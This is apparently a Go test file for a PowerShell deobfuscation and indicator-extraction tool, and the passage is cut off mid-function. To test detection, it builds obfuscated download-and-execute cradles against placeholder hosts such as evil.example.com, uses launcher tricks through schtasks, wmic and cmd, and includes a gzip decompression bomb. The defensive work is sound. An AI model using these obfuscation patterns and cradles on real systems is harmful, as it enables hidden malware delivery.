package unmask

import (
	"bytes"
	"compress/flate"
	"compress/gzip"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"regexp"
	"runtime"
	"runtime/debug"
	"runtime/metrics"
	"slices"
	"strconv"
	"strings"
	"testing"
	"time"
	"unicode/utf16"
)

func xorScript(plain string, key byte) string {
	var hex []string
	for _, c := range []byte(plain) {
		hex = append(hex, fmt.Sprintf("0x%02X", c^key))
	}
	return fmt.Sprintf("$b = %s; -join ($b | ForEach-Object { [char]($_ -bxor 0x%02X) })", strings.Join(hex, ","), key)
}

func encodedCommandScript(script string) string {
	var raw []byte
	for _, u := range utf16.Encode([]rune(script)) {
		raw = append(raw, byte(u), byte(u>>8))
	}
	return "powershell.exe -NoProfile -NonInteractive -EncodedCommand " + base64.StdEncoding.EncodeToString(raw)
}

func last(r Result) string {
	if len(r.Layers) == 0 {
		return ""
	}
	return r.Layers[len(r.Layers)-1].Output
}

func hasIOC(r Result, kind, value string) bool {
	for _, i := range r.IOCs {
		if i.Kind == kind && i.Value == value {
			return true
		}
	}
	return false
}

func TestXorByteArray(t *testing.T) {
	r := Run(xorScript("example.com", 0x5a), Options{})
	if last(r) != "example.com" {
		t.Fatalf("decoded %q, layers %+v", last(r), r.Layers)
	}
	if !strings.Contains(r.Layers[0].Technique, "xor 0x5a") {
		t.Errorf("technique = %q", r.Layers[0].Technique)
	}
	if !hasIOC(r, "domain", "example.com") {
		t.Errorf("IOCs = %+v", r.IOCs)
	}
}

func TestEncodedCommand(t *testing.T) {
	r := Run(encodedCommandScript("Invoke-WebRequest http://example.com/a.ps1"), Options{})
	if last(r) != "Invoke-WebRequest http://example.com/a.ps1" {
		t.Fatalf("decoded %q", last(r))
	}
	if !hasIOC(r, "url", "http://example.com/a.ps1") {
		t.Errorf("IOCs = %+v", r.IOCs)
	}
}

func TestNestedLayers(t *testing.T) {
	r := Run(encodedCommandScript(xorScript("evil.example.com", 0x21)), Options{})
	if len(r.Layers) != 3 { // the launcher, its base64, the byte array
		t.Fatalf("%d layers, want 3: %+v", len(r.Layers), r.Layers)
	}
	if last(r) != "evil.example.com" || !hasIOC(r, "domain", "evil.example.com") {
		t.Errorf("final=%q iocs=%+v", last(r), r.IOCs)
	}
}

func TestMaxDepthStopsEarly(t *testing.T) {
	r := Run(encodedCommandScript(xorScript("evil.example.com", 0x21)), Options{MaxDepth: 1})
	if len(r.Layers) != 1 {
		t.Fatalf("%d layers, want 1", len(r.Layers))
	}
}

// TestDefaultLimits: what is not above 0 stands for the default.
func TestDefaultLimits(t *testing.T) {
	src := "Write-Output done"
	for range 13 {
		src = "iex '" + strings.ReplaceAll(src, "'", "''") + "'"
	}
	for _, n := range []int{0, -1} {
		if r := Run(src, Options{MaxDepth: n, MaxOutput: n, MaxSteps: n}); len(r.Layers) != 12 {
			t.Errorf("%d: %d layers", n, len(r.Layers))
		}
	}
}

// TestResultJSON: a Result without layers or indicators has empty lists.
func TestResultJSON(t *testing.T) {
	for _, src := range []string{"", "Get-Date"} {
		if b, err := json.Marshal(Run(src, Options{})); err != nil || string(b) != `{"layers":[],"iocs":[]}` {
			t.Errorf("Run(%q): %s, %v", src, b, err)
		}
	}
}

func TestCharCodesAndConcat(t *testing.T) {
	var parts []string
	for _, c := range "http://example.com/x" {
		parts = append(parts, fmt.Sprintf("[char]%d", c))
	}
	r := Run(strings.Join(parts, "+"), Options{})
	if !hasIOC(r, "url", "http://example.com/x") {
		t.Fatalf("layers %+v iocs %+v", r.Layers, r.IOCs)
	}

	r = Run(`$u = 'ht'+'tp://exa'+'mple.com'+'/p'`, Options{})
	if !strings.Contains(last(r), "'http://example.com/p'") {
		t.Errorf("concat result %q", last(r))
	}

	r = Run(`$u = "ht"+"tps://example.com"`, Options{})
	if !strings.Contains(last(r), `'https://example.com'`) {
		t.Errorf("double-quoted concat result %q", last(r))
	}
}

func TestHexCharCodes(t *testing.T) {
	r := Run("[char]0x68+[char]0x69", Options{})
	if last(r) != "'hi'" {
		t.Errorf("got %q", last(r))
	}
}

// TestBackticks: a backtick in front of a letter that it does not change goes.
func TestBackticks(t *testing.T) {
	if r := Run("Inv`oke-Expre`ssion $x", Options{}); last(r) != "Invoke-Expression $x" {
		t.Errorf("layers %s", layersOf(r))
	}
	if r := Run("\"a`nb`tc\"; I`nvoke", Options{}); len(r.Layers) != 0 { // `n is a line end in a word too
		t.Errorf("layers %s", layersOf(r))
	}
}

func TestBase64LiteralUTF8AndUTF16(t *testing.T) {
	plain := "Write-Host http://example.com/p"
	lit := base64.StdEncoding.EncodeToString([]byte(plain))
	r := Run(fmt.Sprintf("[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('%s'))", lit), Options{})
	if last(r) != plain {
		t.Fatalf("utf-8 decode got %q", last(r))
	}

	var raw []byte
	for _, u := range utf16.Encode([]rune(plain)) {
		raw = append(raw, byte(u), byte(u>>8))
	}
	r = Run(fmt.Sprintf(`[Convert]::FromBase64String("%s")`, base64.StdEncoding.EncodeToString(raw)), Options{})
	if last(r) != plain {
		t.Fatalf("utf-16 decode got %q", last(r))
	}
}

func TestBase64WithCompression(t *testing.T) {
	plain := "iex (New-Object Net.WebClient).DownloadString('http://example.com/s')"
	var fb bytes.Buffer
	fw, _ := flate.NewWriter(&fb, flate.BestCompression)
	_, _ = fw.Write([]byte(plain))
	_ = fw.Close()
	var gb bytes.Buffer
	gw := gzip.NewWriter(&gb)
	_, _ = gw.Write([]byte(plain))
	_ = gw.Close()

	for name, data := range map[string][]byte{"deflate": fb.Bytes(), "gzip": gb.Bytes()} {
		script := fmt.Sprintf("[IO.Compression.DeflateStream]... FromBase64String('%s')", base64.StdEncoding.EncodeToString(data))
		r := Run(script, Options{})
		if last(r) != plain || !strings.Contains(r.Layers[0].Technique, name) {
			t.Errorf("%s: got %q via %+v", name, last(r), r.Layers)
		}
	}
}

func TestNoFalsePositives(t *testing.T) {
	inputs := map[string]string{
		"plain command":      "Get-Process | Sort-Object CPU",
		"execution policy":   "powershell -ExecutionPolicy RemoteSigned -File run.ps1",
		"numbers no hint":    "$ports = 80,443,8080,8443",
		"ip-like numbers":    "$v = 1,2,3,4,5,6",
		"binary base64":      "[Convert]::FromBase64String('AAECAwQFBgcICQoLDA0ODw==')",
		"empty":              "",
		"unterminated quote": `'abc`,
	}
	for name, in := range inputs {
		r := Run(in, Options{})
		if len(r.Layers) != 0 {
			t.Errorf("%s: unexpected layers %+v", name, r.Layers)
		}
	}
}

func layersOf(r Result) string {
	var b strings.Builder
	for _, l := range r.Layers {
		fmt.Fprintf(&b, "[%s: %q]", l.Technique, l.Output)
	}
	return b.String()
}

func TestRunFoldThenIex(t *testing.T) {
	for in, want := range map[string]string{
		`iex ("{1}{0}" -f 'Host ok','Write-')`: `[iex: "Write-Host ok"]`,
		`('Write-'+'Host ok') | iex`:           `[iex: "Write-Host ok"]`,
		`iex "iex ('Write-'+'Host ok')"`:       `[iex: "iex ('Write-'+'Host ok')"][iex: "Write-Host ok"]`,
		`&('Wri'+'te-Host') ('o'+'k')`:         `[fold: "Write-Host 'ok'"]`,
		"\ufeffiex ('Write-'+'Host ok')":       `[iex: "Write-Host ok"]`,
		"\ufeffWrite-Host":                     ``,
		// The rest of the script is shown before the code it runs, and
		// several pieces of code follow one another as they run.
		`$a = 'b'+'c'; iex ('Write-'+'Host ok')`: `[fold: "$a = 'bc'; iex 'Write-Host ok'"][iex: "Write-Host ok"]`,
		`foo; iex 'Write-Host ok'`:               `[iex: "Write-Host ok"]`,
		`iex ('a '+'1'); iex ('b '+'2')`:         `[fold: "iex 'a 1'; iex 'b 2'"][iex: "a 1\nb 2"]`,
	} {
		if got := layersOf(Run(in, Options{})); got != want {
			t.Errorf("Run(%q)\n got %s\nwant %s", in, got, want)
		}
	}
}

func TestRunLauncher(t *testing.T) {
	enc := strings.Fields(encodedCommandScript("iex ('Write-'+'Host ok')"))
	b64 := enc[len(enc)-1]
	for in, want := range map[string]string{
		`powershell -nop -c "iex ('Write-'+'Host ok')"`:             `[launcher (ps): "iex ('Write-'+'Host ok')"][iex: "Write-Host ok"]`,
		`cmd /c "set x=Write-Host ok&& powershell iex $env:x"`:      `[launcher (var): "Write-Host ok"]`,
		`cmd /c "echo Write-Host ok | powershell -"`:                `[launcher (stdin): "Write-Host ok"]`,
		`cmd /c powershell -c powershell -c Get-Date`:               `[launcher (cmd): "powershell -c Get-Date"][launcher (ps): "Get-Date"]`,
		`iex 'powershell -c Get-Date'`:                              `[iex: "powershell -c Get-Date"][launcher (ps): "Get-Date"]`,
		"\ufeffpowershell -c Get-Date":                              `[launcher (ps): "Get-Date"]`,
		`powershell -e ` + b64:                                      `[launcher (ps): "-enc ` + b64 + `"][encoded-command (utf-16le): "iex ('Write-'+'Host ok')"][iex: "Write-Host ok"]`,
		`schtasks /create /tn a /tr "powershell -enc ` + b64 + ` "`: `[encoded-command (utf-16le): "iex ('Write-'+'Host ok')"][iex: "Write-Host ok"]`,
		`powershell -c ` + strings.Repeat("a", 100):                 ``,
	} {
		if got := layersOf(Run(in, Options{MaxOutput: 99})); got != want {
			t.Errorf("Run(%q)\n got %s\nwant %s", in, got, want)
		}
	}
}

// Log events cut scripts off anywhere.
func TestMangledInput(t *testing.T) {
	for _, in := range []string{`"iex ('a'+'b`, `iex ("{0}" -f 'x'`, `iex ('a'+'b`, `iex ("{0}" -f 'x`, "\xff\xfe'a'+'b'", `$(`, `@'`, "`"} {
		_ = Run(in, Options{})
	}
	if got := last(Run(`iex ("{1}{0}" -f 'Host ok','Write-'`, Options{})); got != "Write-Host ok" {
		t.Errorf("unclosed parenthesis: %q", got)
	}
	if got := last(Run(`&('Write-'+'Host') ('a'+'b'); $x = 'c`, Options{})); got != "Write-Host 'ab'; $x = 'c" {
		t.Errorf("cut off in a string: %q", got)
	}
}

func TestNoFalsePositivesScript(t *testing.T) {
	script := `param([string]$Path = 'C:\Logs', [int]$Days = 30)
$ErrorActionPreference = 'Stop'
$limit = (Get-Date).AddDays(-$Days)
$count = 0
$report = "$Path\report.txt"
$line = '-' * 60
foreach ($file in Get-ChildItem -Path $Path -Filter *.log | Where-Object { $_.LastWriteTime -lt $limit }) {
    try {
        Remove-Item -Path $file.FullName -Force
        $count++
    } catch {
        Write-Warning ("Could not remove {0}: {1}" -f $file.Name, $_.Exception.Message)
    }
}
$summary = @{ Path = $Path; Removed = $count }
Add-Content -Path $report -Value ($line + "\r\n" + $summary.Path)
Write-Output "Done: $count"
`
	if r := Run(script, Options{}); len(r.Layers) != 0 {
		t.Errorf("unexpected layers %s", layersOf(r))
	}
}

func TestMaxSteps(t *testing.T) {
	if r := Run(`iex ('Write-'+'Host ok')`, Options{MaxSteps: 5}); strings.Contains(layersOf(r), "[iex") {
		t.Errorf("folded on 5 steps: %s", layersOf(r))
	}
	// A layer that needs more than it may have is not carried on in the
	// next one: a long script would be folded piece by piece.
	r := Run(strings.Repeat("foo ('a'+'b'+[char]99);", 1000), Options{MaxSteps: 2000})
	if n := strings.Count(layersOf(r), "[fold"); n != 1 {
		t.Errorf("%d fold layers, want 1", n)
	}
}

func TestLayersStayWithinMaxOutput(t *testing.T) {
	in := "$x='" + strings.Repeat("a", 60) + "'; iex ('b '+$x); iex ('c '+$x); foo ('d'+$x)"
	for _, l := range Run(in, Options{MaxOutput: 100}).Layers {
		if len(l.Output) > 100 {
			t.Errorf("%s layer of %d bytes", l.Technique, len(l.Output))
		}
	}
	// So is what a decoder reads before the fold.
	in = "$x='a'+'b'; iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('" +
		base64.StdEncoding.EncodeToString([]byte("Write-Host http://example.com/a")) + "')))"
	if r := Run(in, Options{MaxOutput: 30}); len(r.Layers) != 0 {
		t.Errorf("layers %s", layersOf(r))
	}
}

func TestIOCExtraction(t *testing.T) {
	text := "connect 192.168.1.10 and 10.0.0.256 then https://Example.com/a?b=1. also [System.Net.Sockets.TcpClient] Microsoft.Win32 mail.example.org"
	r := Run(text, Options{})
	for kind, v := range map[string]string{
		"ipv4":   "192.168.1.10",
		"url":    "https://Example.com/a?b=1",
		"domain": "mail.example.org",
	} {
		if !hasIOC(r, kind, v) {
			t.Errorf("missing %s %s in %+v", kind, v, r.IOCs)
		}
	}
	for _, bad := range []string{"10.0.0.256", "system.net.sockets", "microsoft.win32", "tcpclient"} {
		for _, i := range r.IOCs {
			if strings.EqualFold(i.Value, bad) {
				t.Errorf("false IOC %+v", i)
			}
		}
	}
	for _, i := range r.IOCs {
		if i.Kind == "domain" && i.Value == "example.com" {
			t.Error("domain inside a URL was reported separately")
		}
	}
}

func TestDefang(t *testing.T) {
	for in, want := range map[string]string{
		"http://example.com/a": "hxxp://example[.]com/a",
		"example.com":          "example[.]com",
		"192.168.1.1":          "192[.]168[.]1[.]1",
		"httpbin.org":          "httpbin[.]org",
	} {
		if got := Defang(in); got != want {
			t.Errorf("Defang(%q) = %q, want %q", in, got, want)
		}
	}
}

func TestOutputCap(t *testing.T) {
	r := Run(xorScript("example.com", 0x5a), Options{MaxOutput: 5})
	if len(r.Layers) != 0 {
		t.Errorf("layer exceeding MaxOutput was kept: %+v", r.Layers)
	}
}

func TestRunDoesNotMutateOrExecute(t *testing.T) {
	in := xorScript("example.com", 0x5a)
	before := in
	_ = Run(in, Options{})
	if in != before {
		t.Error("input changed")
	}
}

// TestRunHostile: up to a megabyte takes neither long nor much memory, not
// even scripts that yield themselves, so that every layer is as long as the
// first.
func TestRunHostile(t *testing.T) {
	size, limit := 1<<20, 3*time.Second
	if underRace() {
		size, limit = size/16, limit*10
	}
	repeat := func(unit string, size int) string { return strings.Repeat(unit, size/len(unit)) }
	quine := func(unit string) string {
		s := `$s={1}{0} {1};iex($s-f$s,[char]39);` + repeat(unit, size/2) + "$q"
		return strings.NewReplacer("{0}", s, "{1}", "'").Replace(s)
	}
	nested := repeat("Write-Host hello; ", size/8)
	for range 4 {
		nested = inPieces(nested) // needs more steps than there are
	}
	srcs := []string{
		nested, quine("$q|iex;"), quine("$x=$q+$q;"), quine("$x=$x+$s;"), quine("$x.a.example.com;"), quine("powershell -c $x;"),
	}
	for _, unit := range []string{
		"iex 'a';foo 'b'+'c';", "'a'|%{iex $_};", "iex ('a'*9999);", "$x='a'*4000000;", "(gv '*mdr*').Name;", "|iex",
		`iex 'a';cmd /c "set x=1&&powershell iex $env:x";`, "'''+", "' + ", `"'a'+"+`, "[char]39+", "0x1,",
	} {
		srcs = append(srcs, repeat(unit, size))
	}
	// Command lines: many processes, much beside them, loops, replacements.
	long := strings.Repeat("a", 4000)
	for _, l := range []struct{ head, unit string }{
		{`cmd /c `, `powershell iex 'a'&`}, {`cmd /c `, `powershell -c $x='b'+'c';foo $x&`}, {`cmd /c powershell a&`, `mshta ('a'+'b')&`},
		{`cmd /c powershell a&`, `echo iex 'a';b&`}, {`cmd /c powershell a&`, `reg add x /d "powershell -c ('a'+'b')"&`},
		{`cmd /v /c set x=` + long + `&powershell a&`, `echo !x:a=b!&`}, {`cmd /v /c set x=` + long + `&powershell a&`, `set x=!x:~1!&`},
		{`cmd /c powershell a&`, `for %i in (a) do set x=b&`}, {`cmd /c powershell a&`, `if a==b (echo a) else `},
		{`cmd /c powershell a&`, `if a==b set x=a&`}, {`cmd /c set x=iex 'a'&`, `powershell iex $env:x;foo&`},
		{`cmd /c `, `echo iex 'a'|powershell iex $input;foo&`}, {`cmd /c `, `start /min "" powershell a&`},
		{`powershell a&`, `powershell a;a;a;a;a;a;a;a;a;a;a;a;a;a;a;a;a;a;a;a&`}, {`echo a|`, `powershell -|`},
		{`wmic process call create "powershell -c `, `\" `}, {`powershell `, `a; `}, {``, `iex 'a';cmd /c "foo 'b'+'c'&powershell a";`},
		{`cmd /c powershell -enc YQA=&`, `foo -enc YQA=&`}, {`cmd /c powershell a&`, `echo a.b.example.com&`},
		{``, `schtasks /tr "powershell -c iwr ('a'+'b')"; `}, {`$b='QUJD';`, `foo -e $b; `}, {`$b='QUJD';"`, ` -e $b`},
		{`foo -enc `, `QQBC`}, {`[Convert]::FromBase64String('`, `YWFh`}, {``, `FromBase64String('QUJD `}, {`foo (`, `'a'+ `},
	} {
		srcs = append(srcs, l.head+repeat(l.unit, size))
	}
	// Bytes: one operation on all of them, and many.
	b64 := "$b='" + repeat("YWFh", size/2) + "';"
	hexed := "$h='" + repeat("61", size/2) + "';"
	var bomb bytes.Buffer
	zw := gzip.NewWriter(&bomb)
	_, _ = zw.Write(make([]byte, 64<<20))
	_ = zw.Close()
	const read = `(New-Object IO.StreamReader(New-Object IO.Compression.GzipStream((New-Object IO.MemoryStream(,$b)),[IO.Compression.CompressionMode]::Decompress))).ReadToEnd();`
	zipped := "$b=[Convert]::FromBase64String('" + base64.StdEncoding.EncodeToString(bomb.Bytes()) + "');"
	for _, l := range []struct{ head, unit string }{
		{b64, "iex([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($b)));"}, {b64, "$x=[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($b));"},
		{b64, "foo([Convert]::FromBase64String($b));"}, {b64, "$x=[Text.Encoding]::Unicode.GetBytes($b);"},
		{b64 + "$b=[Convert]::FromBase64String($b);", "[array]::Reverse($b);"}, {b64 + "$b=[Convert]::FromBase64String($b);", "$x=-join($b|%{[char]($_ -bxor 1)});"},
		{hexed, "$x=-join($h -split '(..)'|?{$_}|%{[char][convert]::ToInt32($_,16)});"}, {hexed, "$x=[byte[]]-split($h -replace '..','0x$& ');"},
		{hexed, "$x=[regex]::Matches($h,'..')|%{$_.Value};"}, {hexed, "$x=$h -split '(..)' -ne '';"},
		{zipped, "iex " + read}, {zipped, "$x=" + read},
	} {
		srcs = append(srcs, l.head+l.unit, l.head+repeat(l.unit, size/2))
	}
	// Decoded text to go on with: a lot of it, and many of them.
	var many strings.Builder
	for i := 0; many.Len() < size; i++ {
		text := fmt.Sprintf("foo ('a'+'b%d')", i)
		fmt.Fprintf(&many, "foo ([Text.Encoding]::ASCII.GetString([Convert]::FromBase64String('%s')));", base64.StdEncoding.EncodeToString([]byte(text)))
	}
	srcs = append(srcs, many.String(), "foo([Text.Encoding]::ASCII.GetString([Convert]::FromBase64String('"+
		base64.StdEncoding.EncodeToString([]byte(repeat("('a'+'b');", size/4*3)))+"')))")
	for _, src := range srcs {
		var took time.Duration
		var peak uint64
		inTime := false
		for try := 0; try < 3 && !inTime; try++ { // the machine may be busy
			start := time.Now()
			peak = peakHeap(func() {
				if n := len(Run(src, Options{}).Layers); n > 12 {
					t.Errorf("%.60q: %d layers", src, n)
				}
			})
			took = time.Since(start)
			inTime = took <= limit || took.Seconds() <= limit.Seconds()*slowdown()
		}
		if !inTime {
			t.Errorf("%.60q took %v", src, took)
		}
		if peak > 512<<20 {
			t.Errorf("%.60q needed %d MB", src, peak>>20)
		}
	}
}

// underRace reports a test binary with the race detector, which makes it many
// times slower.
func underRace() bool {
	bi, ok := debug.ReadBuildInfo()
	return ok && slices.Contains(bi.Settings, debug.BuildSetting{Key: "-race", Value: "true"})
}

// slowdown is how many times as long as on the machine that the time limits
// were set on work takes here and now, but at least 1. It times a job with
// nothing of this module in it, so that code of ours that gets slower does not
// make its own limit longer.
func slowdown() float64 {
	usual := 125 * time.Millisecond
	if underRace() {
		usual = 2 * time.Second
	}
	text := strings.Repeat("Write-Host hello; ", 1<<16)
	start := time.Now()
	regexp.MustCompile(`(?i)\b[a-z]+-[a-z]+\b`).FindAllString(text, -1)
	return max(1, time.Since(start).Seconds()/usual.Seconds())
}

// peakHeap is the most the heap held, in bytes, while f ran.
func peakHeap(f func()) uint64 {
	runtime.GC()
	stop, peak := make(chan struct{}), make(chan uint64)
	go func() {
		sample := []metrics.Sample{{Name: "/memory/classes/heap/objects:bytes"}}
		var most uint64
		for {
			metrics.Read(sample)
			most = max(most, sample[0].Value.Uint64())
			select {
			case <-stop:
				peak <- most
				return
			case <-time.After(2 * time.Millisecond):
			}
		}
	}()
	f()
	close(stop)
	return <-peak
}

func TestEverydayCodeHasNoLayers(t *testing.T) {
	for _, src := range []string{
		`if ($x -eq [string]::Empty) { foo }`, `$base='C:\x'; $ext='.txt'; Get-Content "$base$ext"`,
		`$a = 'x'; $b = "$a"`, `'a','b' -join ','`, `'C:\a'.Replace('\','/')`,
		`$name='report'; Get-Content "$name.txt"`, `$n='a'; $d='C:\x'; Import-Module "$d\$n.psm1"; & "$d\$n.exe"`,
		`$d='C:\x'; $f='b.dll'; Join-Path $d $f; Join-Path $d "lib.$f"`, `'C:\a','b.dll' -join '\'`,
		`$n='app'; $v='1.2.3'; $z="$n-$v.zip"; $n + '.config.json'`, `$ns='System'; "$ns.Net"; $t='WebClient'; "Net.$t"`,
		`$u='http://example.com/a/'; iwr $u.TrimEnd('/'); iwr $u.ToLower(); Write-Host "get $u"; Write-Host ('from ' + $u)`,
		`$u='http://example.com/a?b'; $u.Substring(0,18); $h='a.example.com','b'; $h[0]`,
	} {
		if r := Run(src, Options{}); len(r.Layers) != 0 {
			t.Errorf("Run(%q): %s", src, layersOf(r))
		}
	}
}

// TestRunDecodesTheRest: what a script does besides running constant code is
// decoded too.
func TestRunDecodesTheRest(t *testing.T) {
	utf8 := func(s string) string { return base64.StdEncoding.EncodeToString([]byte(s)) }
	enc := encodedCommandScript
	decode := func(s string) string {
		return "[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('" + utf8(s) + "'))"
	}
	a, b, c := "iwr http://a.example.com/first", "iwr http://b.example.com/second", "iwr http://c.example.com/third"
	for _, tt := range []struct {
		src  string
		last string // of the main line
		all  []string
	}{
		{"iex 'cls'; " + enc(a), "cls", []string{a}},
		{"iex 'Set-StrictMode -Off'; $b=[Convert]::FromBase64String('" + utf8(a) + "')", "Set-StrictMode -Off", []string{a}},
		{"$z=" + decode(a) + "; iex 'foo'; iex $z", "foo", []string{a}},
		{"iex '" + enc(a) + "'; " + enc(b) + "; " + enc(c), a, []string{b, c}},
		{"if ($q) { iex '" + enc(a) + "'; " + enc(b) + " }", a, []string{b}},
		{"iex 'cls'; " + enc("iex 'dir'; "+enc(b)), "cls", []string{"dir", b}},
		{"iex 'cls'; " + enc("iex ('di'+'r')"), "cls", []string{"dir"}},
		{`iex 'cls'; powershell -c "iex ('di'+'r')"; cmd /c "powershell -c Get-Date"`, "cls", []string{`"dir"`, `"Get-Date"`}},
		{"if ($q) { iex 'cls'; $a = [char[]](100,105,114,32,99,58,92) }", "cls", []string{`dir c:\\`}},
	} {
		r := Run(tt.src, Options{})
		if len(r.Layers) == 0 || r.Layers[len(r.Layers)-1].Output != tt.last {
			t.Errorf("Run(%q)\n%s\nlast is not %q", tt.src, layersOf(r), tt.last)
		}
		seen := map[string]int{}
		for _, l := range r.Layers {
			if seen[l.Output]++; seen[l.Output] > 1 {
				t.Errorf("Run(%q): %q twice", tt.src, l.Output)
			}
		}
		for _, want := range tt.all {
			if !strings.Contains(layersOf(r), want) {
				t.Errorf("Run(%q)\n%s\nlacks %q", tt.src, layersOf(r), want)
			}
		}
		if n := len(r.Layers); n > 1 {
			if r = Run(tt.src, Options{MaxDepth: n - 1}); len(r.Layers) != n-1 {
				t.Errorf("Run(%q): %d layers of %d", tt.src, len(r.Layers), n-1)
			}
		}
	}
}

// TestRunSinksApart: two strings a script runs are not one script; what
// stands between them may change a variable.
func TestRunSinksApart(t *testing.T) {
	for src, not := range map[string]string{
		`iex '$u="http://a"'; $u='http://z'; iex 'foo ($u+"/c"+"/d")'`:       "http://a/c/d",
		`if($env:Q){iex '$u="a"'}else{iex '$u="b"'}; iex 'foo ($u+"c"+"d")'`: "bcd",
		`iex 'iex ''$u="a"'''; $u='z'; iex 'iex ''foo ($u+"c"+"d")'''`:       "acd",
		`iex '$u="a"'; $u='z'; iex 'foo ($u+[char]99+"d")'`:                  "acd",
	} {
		if r := Run(src, Options{}); strings.Contains(layersOf(r), not) || !strings.Contains(layersOf(r), "foo (") {
			t.Errorf("Run(%q): %s", src, layersOf(r))
		}
	}
	r := Run(`iex 'foo ("a"+"b")'; iex '&("ba"+"r")'`, Options{})
	if got := r.Layers[len(r.Layers)-1].Output; got != "foo 'ab'\nbar" {
		t.Errorf("each is folded by itself: %q", got)
	}
}

// TestRunManySinks: the cost of a script with many statements is linear, and
// so is that of cutting its code to the size limit.
func TestRunManySinks(t *testing.T) {
	src := strings.Repeat("iex 'ab'; foo 'c';", 1<<14)
	for _, o := range []Options{{}, {MaxOutput: 10}, {MaxOutput: 1}, {MaxOutput: 1 << 14}} {
		start := time.Now()
		r := Run(src, o)
		if d := time.Since(start); d > 30*time.Second {
			t.Errorf("%+v took %v", o, d)
		}
		for _, l := range r.Layers {
			if l.Output == "" || o.MaxOutput > 0 && len(l.Output) > o.MaxOutput {
				t.Errorf("%+v: a layer of %d bytes", o, len(l.Output))
			}
		}
	}
}

// inPieces is an iex of code cut into pieces of eight bytes.
func inPieces(code string) string {
	var b strings.Builder
	for i := 0; i < len(code); i += 8 {
		if i > 0 {
			b.WriteByte('+')
		}
		b.WriteString("'" + strings.ReplaceAll(code[i:min(i+8, len(code))], "'", "''") + "'")
	}
	return "iex (" + b.String() + ")"
}

// TestRunBudget: every script has a budget of its own, and a Run has five
// times that.
func TestRunBudget(t *testing.T) {
	payload := strings.Repeat("Write-Host hello; ", 140<<10/18) + "END"
	if r := Run(inPieces(inPieces(inPieces(payload))), Options{}); last(r) != payload {
		t.Errorf("three layers around %d bytes: %d layers decoded", len(payload), len(r.Layers))
	}

	one := "iex (-join (" + strings.Repeat("'aaaaaaaa',", 99) + "'aaaaaaaa'))"
	src := strings.Repeat("iex '"+strings.ReplaceAll(one, "'", "''")+"';", 20)
	for steps, want := range map[int]struct{ least, most int }{
		4000: {20, 20}, // enough for all
		1400: {5, 15},  // each fits, but not all of them
		100:  {0, 0},   // none fits
	} {
		r := Run(src, Options{MaxSteps: steps})
		n := strings.Count(last(r), strings.Repeat("a", 800))
		if n < want.least || n > want.most {
			t.Errorf("MaxSteps %d: %d of 20 scripts folded, want %d to %d", steps, n, want.least, want.most)
		}
	}
}

// TestIndicatorsPutTogether: an indicator no operand shows by itself is
// hidden, however plain the expression.
func TestIndicatorsPutTogether(t *testing.T) {
	for _, tt := range [][3]string{
		{`$b='http://evil.example.com';$f='/a.ps1';iwr "$b$f" -OutFile x`, "url", "http://evil.example.com/a.ps1"},
		{`$b='http://evil.example.com';$f='a.ps1';iwr "$b/$f" -OutFile x`, "url", "http://evil.example.com/a.ps1"},
		{encodedCommandScript(`$s='http://192.0.2.7';$p='/a.ps1';iex (New-Object Net.WebClient).DownloadString($s+$p)`), "url", "http://192.0.2.7/a.ps1"},
		{`$h='evil.example.com'; iwr "http://$h/a"`, "url", "http://evil.example.com/a"},
		{`$u='hxxp://evil.example.com/a.ps1'.Replace('hxxp','http'); iwr $u`, "url", "http://evil.example.com/a.ps1"},
		{`$u='hxxp://evil.example.com/a.ps1'; iwr $u.Replace('hxxp','http')`, "url", "http://evil.example.com/a.ps1"},
		{`$u='hxxp://evil.example.com/a.ps1' -replace 'hxxp','http'; iwr $u`, "url", "http://evil.example.com/a.ps1"},
		{`iwr ('http:||evil.example.com|a.ps1'.Replace('|','/'))`, "url", "http://evil.example.com/a.ps1"},
		{`$ip = '192','0','2','44' -join '.'`, "ipv4", "192.0.2.44"},
		{`$a='192.0'; $b='2.44'; ping "$a.$b"`, "ipv4", "192.0.2.44"},
		{`iwr ('evil','example','com' -join '.')`, "domain", "evil.example.com"},
		{`iwr 'evil[.]example[.]com'.Replace('[.]','.')`, "", ""}, // two arguments
		{`iwr ('evil[.]example[.]com'.Replace('[.]','.'))`, "domain", "evil.example.com"},
		{`$l='xevil.example.com','b'; iwr $l[0].Substring(1)`, "domain", "evil.example.com"},
	} {
		if r := Run(tt[0], Options{}); tt[1] != "" && !hasIOC(r, tt[1], tt[2]) {
			t.Errorf("Run(%q)\n%s\n%v lacks %s", tt[0], layersOf(r), r.IOCs, tt[2])
		}
	}
}

// Text that a script makes of bytes and does not run where it stands is read
// as a script of its own, and names no indicator that it does not hold.
func TestRunDecodedText(t *testing.T) {
	b64 := func(s string) string { return base64.StdEncoding.EncodeToString([]byte(s)) }
	const plain = `IEX (New-Object Net.WebClient).DownloadString('http://example.com/a')`
	hidden := `iex ('IEX (New-Object Net.WebClient).DownloadString(''http://exam'+'ple.com/a'')')`
	text := func(s string) string {
		return `[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('` + b64(s) + `'))`
	}
	utf16 := `[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('` + encoded(plain) + `'))`
	for in, want := range map[string]string{
		`foo (` + text(hidden) + `)`:                                "fold, base64 (utf-8), iex",
		`foo (` + text(plain) + `);foo`:                             "fold, base64 (utf-8)",
		`$t=` + text(hidden) + `;iex $t`:                            "fold, iex, iex",
		`$t=` + text(hidden) + `;foo;iex $t`:                        "fold, base64 (utf-8), iex",
		`foo (` + text(hidden) + `) (` + text("Write-Host b") + `)`: "fold, base64 (utf-8), iex, bytes",
		`foo (` + utf16 + `)`:                                       "fold, base64 (utf-16le)",
		`iex (` + utf16 + `)`:                                       "base64 (utf-16le), iex",
	} {
		r := Run(in, Options{})
		var got []string
		for _, l := range r.Layers {
			got = append(got, l.Technique)
		}
		if s := strings.Join(got, ", "); s != want {
			t.Errorf("Run(%q): %s, want %s\n%s", in, s, want, layersOf(r))
		}
		if len(r.IOCs) != 1 || !hasIOC(r, "url", "http://example.com/a") {
			t.Errorf("Run(%q): %+v", in, r.IOCs)
		}
	}
	// What a decoder reads in the script as it was is not lost when the fold
	// makes text of it that means nothing without the code that is left.
	const payload = `iwr http://p.example.com/x|iex`
	key3 := []byte(payload)
	var list []string
	for i := range key3 {
		key3[i] ^= 3
